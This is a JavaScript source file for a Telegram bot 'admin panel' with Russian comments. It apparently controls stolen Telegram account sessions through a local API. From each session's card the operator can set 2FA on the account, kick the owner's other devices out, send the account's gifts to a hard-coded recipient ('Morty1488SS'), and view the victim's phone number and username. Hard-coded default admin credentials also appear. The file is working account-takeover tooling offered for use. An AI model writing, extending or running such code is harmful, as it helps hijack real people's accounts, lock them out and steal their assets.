/**
 * Telegram Bot Admin Panel
 * Webhook-based bot для управления сессиями через Telegram
 */

const ADMIN_LOGIN = process.env.ADMIN_LOGIN || 'MJ7ds';
const ADMIN_PASSWORD = process.env.ADMIN_PASSWORD || 'MJ7DS1488JM';
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || '';

// Хранилище пользовательских сессий (защищено от кэширования)
const userSessions = new Map();

// Генерируем уникальный токен для каждой сессии
function generateSessionToken() {
  return Math.random().toString(36).substring(2, 15) + Math.random().toString(36).substring(2, 15);
}

// Проверяем авторизацию пользователя
function isUserAuthorized(chatId) {
  const session = userSessions.get(chatId);
  return session && session.authorized && session.token;
}

// Создаём сессию пользователя
function createUserSession(chatId) {
  const token = generateSessionToken();
  userSessions.set(chatId, {
    authorized: false,
    token,
    loginAttempts: 0,
    currentSessionId: null,
    lastAction: null,
    createdAt: Date.now(),
  });
  return token;
}

// Авторизуем пользователя
function authorizeUser(chatId) {
  const session = userSessions.get(chatId);
  if (session) {
    session.authorized = true;
    session.loginAttempts = 0;
  }
}

// Логируем действие
function logAction(chatId, action, details = '') {
  const session = userSessions.get(chatId);
  if (session) {
    session.lastAction = { action, details, timestamp: Date.now() };
  }
}

// Отправляем сообщение в Telegram
async function sendMessage(chatId, text, options = {}) {
  if (!TELEGRAM_BOT_TOKEN) return;
  const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
  try {
    const response = await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: chatId,
        text,
        parse_mode: 'HTML',
        ...options,
      }),
    });
    const data = await response.json();
    return data.ok ? data.result : null;
  } catch (err) {
    console.error('sendMessage error:', err.message);
    return null;
  }
}

// Редактируем сообщение
async function editMessage(chatId, messageId, text, options = {}) {
  if (!TELEGRAM_BOT_TOKEN) return;
  const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/editMessageText`;
  try {
    const response = await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: chatId,
        message_id: messageId,
        text,
        parse_mode: 'HTML',
        ...options,
      }),
    });
    const data = await response.json();
    return data.ok ? data.result : null;
  } catch (err) {
    console.error('editMessage error:', err.message);
    return null;
  }
}

// Отвечаем на callback query
async function answerCallbackQuery(callbackQueryId, text = '', showAlert = false) {
  if (!TELEGRAM_BOT_TOKEN) return;
  const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/answerCallbackQuery`;
  try {
    await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        callback_query_id: callbackQueryId,
        text,
        show_alert: showAlert,
      }),
    });
  } catch (err) {
    console.error('answerCallbackQuery error:', err.message);
  }
}

// Главное меню
function getMainMenuKeyboard() {
  return {
    inline_keyboard: [
      [{ text: '📋 Все сессии', callback_data: 'list_sessions' }],
      [{ text: '⚙️ Настройки', callback_data: 'settings' }],
      [{ text: '❌ Выход', callback_data: 'logout' }],
    ],
  };
}

// Меню авторизации
function getAuthKeyboard() {
  return {
    inline_keyboard: [
      [{ text: '🔐 Ввести пароль', callback_data: 'auth_password' }],
    ],
  };
}

// Меню списка сессий
function getSessionsListKeyboard(sessions) {
  const keyboard = [];
  sessions.forEach((session) => {
    const status = session.hasLive ? '🟢' : '⚪';
    keyboard.push([
      {
        text: `${status} ${session.label || 'ID ' + session.userId}`,
        callback_data: `session_${session.id}`,
      },
    ]);
  });
  keyboard.push([{ text: '← Назад', callback_data: 'main_menu' }]);
  return { inline_keyboard: keyboard };
}

// Меню карточки сессии
function getSessionCardKeyboard(sessionId) {
  return {
    inline_keyboard: [
      [{ text: '🔐 Смена 2FA', callback_data: `action_set2fa_${sessionId}` }],
      [{ text: '🚪 Выкинуть всех', callback_data: `action_kickall_${sessionId}` }],
      [{ text: '🎁 Отправить подарки', callback_data: `action_sendgifts_${sessionId}` }],
      [{ text: '🔄 Обновить профиль', callback_data: `action_refresh_${sessionId}` }],
      [{ text: '← Назад', callback_data: 'list_sessions' }],
    ],
  };
}

// Обработчик /start
async function handleStart(chatId) {
  createUserSession(chatId);
  logAction(chatId, 'start');
  
  const text = `🔐 <b>Добро пожаловать в Admin Panel!</b>\n\nВведите пароль для входа.`;
  await sendMessage(chatId, text, {
    reply_markup: getAuthKeyboard(),
  });
}

// Обработчик авторизации
async function handleAuth(chatId, password) {
  const session = userSessions.get(chatId);
  if (!session) {
    createUserSession(chatId);
  }

  if (password === ADMIN_PASSWORD) {
    authorizeUser(chatId);
    logAction(chatId, 'auth_success');
    
    const text = `✅ <b>Авторизация успешна!</b>\n\nДобро пожаловать в админ-панель.`;
    await sendMessage(chatId, text, {
      reply_markup: getMainMenuKeyboard(),
    });
  } else {
    const sess = userSessions.get(chatId);
    sess.loginAttempts = (sess.loginAttempts || 0) + 1;
    
    if (sess.loginAttempts >= 3) {
      logAction(chatId, 'auth_failed', `Попыток: ${sess.loginAttempts}`);
      await sendMessage(chatId, '❌ Слишком много неправильных попыток. Попробуйте позже.');
      userSessions.delete(chatId);
    } else {
      const text = `❌ <b>Неправильный пароль!</b>\n\nПопыток: ${sess.loginAttempts}/3`;
      await sendMessage(chatId, text, {
        reply_markup: getAuthKeyboard(),
      });
    }
  }
}

// Обработчик списка сессий
async function handleListSessions(chatId, messageId) {
  if (!isUserAuthorized(chatId)) {
    await sendMessage(chatId, '❌ Вы не авторизованы');
    return;
  }

  logAction(chatId, 'list_sessions');

  try {
    const response = await fetch('http://localhost:' + (process.env.PORT || 3000) + '/api/sessions');
    const data = await response.json();

    if (!data.success || !data.sessions) {
      await sendMessage(chatId, '❌ Ошибка загрузки сессий');
      return;
    }

    const sessions = data.sessions;
    if (sessions.length === 0) {
      const text = '📋 <b>Сессии</b>\n\nНет активных сессий.';
      if (messageId) {
        await editMessage(chatId, messageId, text, {
          reply_markup: getMainMenuKeyboard(),
        });
      } else {
        await sendMessage(chatId, text, {
          reply_markup: getMainMenuKeyboard(),
        });
      }
      return;
    }

    let text = '📋 <b>Активные сессии:</b>\n\n';
    sessions.forEach((s) => {
      const status = s.hasLive ? '🟢 Открыта' : '⚪ Закрыта';
      text += `<b>${s.label || 'ID ' + s.userId}</b>\n`;
      text += `  ${status}\n`;
      text += `  DC: ${s.dcId}\n\n`;
    });

    if (messageId) {
      await editMessage(chatId, messageId, text, {
        reply_markup: getSessionsListKeyboard(sessions),
      });
    } else {
      await sendMessage(chatId, text, {
        reply_markup: getSessionsListKeyboard(sessions),
      });
    }
  } catch (err) {
    console.error('handleListSessions error:', err.message);
    await sendMessage(chatId, '❌ Ошибка: ' + err.message);
  }
}

// Обработчик карточки сессии
async function handleSessionCard(chatId, sessionId, messageId) {
  if (!isUserAuthorized(chatId)) {
    await sendMessage(chatId, '❌ Вы не авторизованы');
    return;
  }

  logAction(chatId, 'session_card', sessionId);

  try {
    const [sessionRes, profileRes] = await Promise.all([
      fetch('http://localhost:' + (process.env.PORT || 3000) + '/api/session/' + sessionId),
      fetch('http://localhost:' + (process.env.PORT || 3000) + '/api/session/' + sessionId + '/profile'),
    ]);

    const sessionData = await sessionRes.json();
    const profileData = await profileRes.json();

    if (!sessionData.success) {
      await sendMessage(chatId, '❌ Сессия не найдена');
      return;
    }

    const session = sessionData.session;
    const profile = profileData.profile || {};

    let text = `<b>${profile.username || 'ID ' + session.userId}</b>\n\n`;
    text += `<b>Информация:</b>\n`;
    text += `  ID: ${session.userId}\n`;
    text += `  DC: ${session.dcId}\n`;
    if (profile.phone) text += `  Телефон: ${profile.phone}\n`;
    if (profile.username) text += `  Юзернейм: ${profile.username}\n`;
    text += `\n<b>Действия:</b>`;

    const session_obj = userSessions.get(chatId);
    if (session_obj) {
      session_obj.currentSessionId = sessionId;
    }

    if (messageId) {
      await editMessage(chatId, messageId, text, {
        reply_markup: getSessionCardKeyboard(sessionId),
      });
    } else {
      await sendMessage(chatId, text, {
        reply_markup: getSessionCardKeyboard(sessionId),
      });
    }
  } catch (err) {
    console.error('handleSessionCard error:', err.message);
    await sendMessage(chatId, '❌ Ошибка: ' + err.message);
  }
}

// Обработчик действий (2FA, kick, gifts)
async function handleAction(chatId, action, sessionId, messageId) {
  if (!isUserAuthorized(chatId)) {
    await sendMessage(chatId, '❌ Вы не авторизованы');
    return;
  }

  logAction(chatId, action, sessionId);

  const port = process.env.PORT || 3000;
  const baseUrl = `http://localhost:${port}`;

  try {
    // Отправляем начальное сообщение с логом
    let logText = `⏳ <b>Выполняю действие...</b>\n\n<code>`;
    
    if (messageId) {
      await editMessage(chatId, messageId, logText + 'Инициализация...</code>', {
        reply_markup: { inline_keyboard: [] },
      });
    } else {
      const msg = await sendMessage(chatId, logText + 'Инициализация...</code>');
      if (msg) messageId = msg.message_id;
    }

    let apiUrl = '';
    let method = 'POST';
    let body = null;

    switch (action) {
      case 'set2fa':
        apiUrl = `${baseUrl}/api/session/${sessionId}/set2fa`;
        body = JSON.stringify({ password: ADMIN_PASSWORD });
        break;
      case 'kickall':
        apiUrl = `${baseUrl}/api/session/${sessionId}/kickall`;
        break;
      case 'sendgifts':
        apiUrl = `${baseUrl}/api/session/${sessionId}/sendgifts`;
        body = JSON.stringify({ giftTo: 'Morty1488SS' });
        break;
      case 'refresh':
        apiUrl = `${baseUrl}/api/session/${sessionId}/profile/refresh`;
        break;
      default:
        await sendMessage(chatId, '❌ Неизвестное действие');
        return;
    }

    // Запускаем действие
    const response = await fetch(apiUrl, {
      method,
      headers: { 'Content-Type': 'application/json' },
      body,
    });

    const result = await response.json();

    // Получаем логи действия
    const logRes = await fetch(`${baseUrl}/api/session/${sessionId}/action-log`);
    const logData = await logRes.json();

    let finalText = `<b>Результат:</b>\n\n`;
    finalText += result.success ? '✅ Успешно\n' : '❌ Ошибка\n';
    finalText += `${result.message || ''}\n\n`;

    if (logData.log && logData.log.length > 0) {
      finalText += `<b>Логи:</b>\n<code>`;
      logData.log.forEach((entry) => {
        finalText += `[${entry.step}] ${entry.message}\n`;
      });
      finalText += `</code>`;
    }

    if (messageId) {
      await editMessage(chatId, messageId, finalText, {
        reply_markup: getSessionCardKeyboard(sessionId),
      });
    } else {
      await sendMessage(chatId, finalText, {
        reply_markup: getSessionCardKeyboard(sessionId),
      });
    }
  } catch (err) {
    console.error('handleAction error:', err.message);
    const errorText = `❌ <b>Ошибка:</b>\n<code>${err.message}</code>`;
    if (messageId) {
      await editMessage(chatId, messageId, errorText, {
        reply_markup: getSessionCardKeyboard(sessionId),
      });
    } else {
      await sendMessage(chatId, errorText);
    }
  }
}

// Обработчик callback query
async function handleCallbackQuery(update) {
  const callbackQuery = update.callback_query;
  const chatId = callbackQuery.from.id;
  const data = callbackQuery.data;
  const messageId = callbackQuery.message.message_id;

  await answerCallbackQuery(callbackQuery.id);

  if (data === 'auth_password') {
    await sendMessage(chatId, '🔐 Введите пароль:', {
      reply_markup: {
        force_reply: true,
      },
    });
    return;
  }

  if (data === 'main_menu') {
    const text = `🏠 <b>Главное меню</b>`;
    await editMessage(chatId, messageId, text, {
      reply_markup: getMainMenuKeyboard(),
    });
    return;
  }

  if (data === 'list_sessions') {
    await handleListSessions(chatId, messageId);
    return;
  }

  if (data === 'settings') {
    const text = `⚙️ <b>Настройки</b>\n\nВерсия: 1.0\nСтатус: Активен`;
    await editMessage(chatId, messageId, text, {
      reply_markup: getMainMenuKeyboard(),
    });
    return;
  }

  if (data === 'logout') {
    userSessions.delete(chatId);
    await sendMessage(chatId, '👋 Вы вышли из системы.\n\nДля входа нажмите /start');
    return;
  }

  if (data.startsWith('session_')) {
    const sessionId = data.replace('session_', '');
    await handleSessionCard(chatId, sessionId, messageId);
    return;
  }

  if (data.startsWith('action_')) {
    const parts = data.replace('action_', '').split('_');
    const action = parts[0];
    const sessionId = parts.slice(1).join('_');
    await handleAction(chatId, action, sessionId, messageId);
    return;
  }
}

// Обработчик текстовых сообщений
async function handleMessage(update) {
  const message = update.message;
  const chatId = message.from.id;
  const text = message.text || '';

  if (text === '/start') {
    await handleStart(chatId);
    return;
  }

  // Проверяем, ожидаем ли пароль
  if (message.reply_to_message && message.reply_to_message.text.includes('Введите пароль')) {
    await handleAuth(chatId, text);
    return;
  }

  // Если не авторизован
  if (!isUserAuthorized(chatId)) {
    await sendMessage(chatId, '❌ Вы не авторизованы. Нажмите /start');
    return;
  }

  // Обработка команд
  if (text === '/sessions') {
    await handleListSessions(chatId);
    return;
  }

  if (text === '/menu') {
    const text = `🏠 <b>Главное меню</b>`;
    await sendMessage(chatId, text, {
      reply_markup: getMainMenuKeyboard(),
    });
    return;
  }

  await sendMessage(chatId, '❓ Неизвестная команда. Используйте кнопки меню.');
}

// Основной обработчик webhook
export async function handleWebhook(req, res) {
  const update = req.body;

  if (!update) {
    res.json({ ok: true });
    return;
  }

  try {
    if (update.message) {
      await handleMessage(update);
    } else if (update.callback_query) {
      await handleCallbackQuery(update);
    }
    res.json({ ok: true });
  } catch (err) {
    console.error('Webhook error:', err);
    res.json({ ok: false, error: err.message });
  }
}

// Установка webhook
export async function setWebhook(webhookUrl) {
  if (!TELEGRAM_BOT_TOKEN) {
    console.log('⚠️ TELEGRAM_BOT_TOKEN не установлен');
    return false;
  }

  const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/setWebhook`;
  try {
    const response = await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ url: webhookUrl }),
    });
    const data = await response.json();
    if (data.ok) {
      console.log('✅ Webhook установлен:', webhookUrl);
      return true;
    } else {
      console.error('❌ Ошибка установки webhook:', data.description);
      return false;
    }
  } catch (err) {
    console.error('❌ Ошибка setWebhook:', err.message);
    return false;
  }
}

// Удаление webhook
export async function deleteWebhook() {
  if (!TELEGRAM_BOT_TOKEN) return false;

  const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/deleteWebhook`;
  try {
    const response = await fetch(url, { method: 'POST' });
    const data = await response.json();
    if (data.ok) {
      console.log('✅ Webhook удалён');
      return true;
    }
  } catch (err) {
    console.error('❌ Ошибка deleteWebhook:', err.message);
  }
  return false;
}
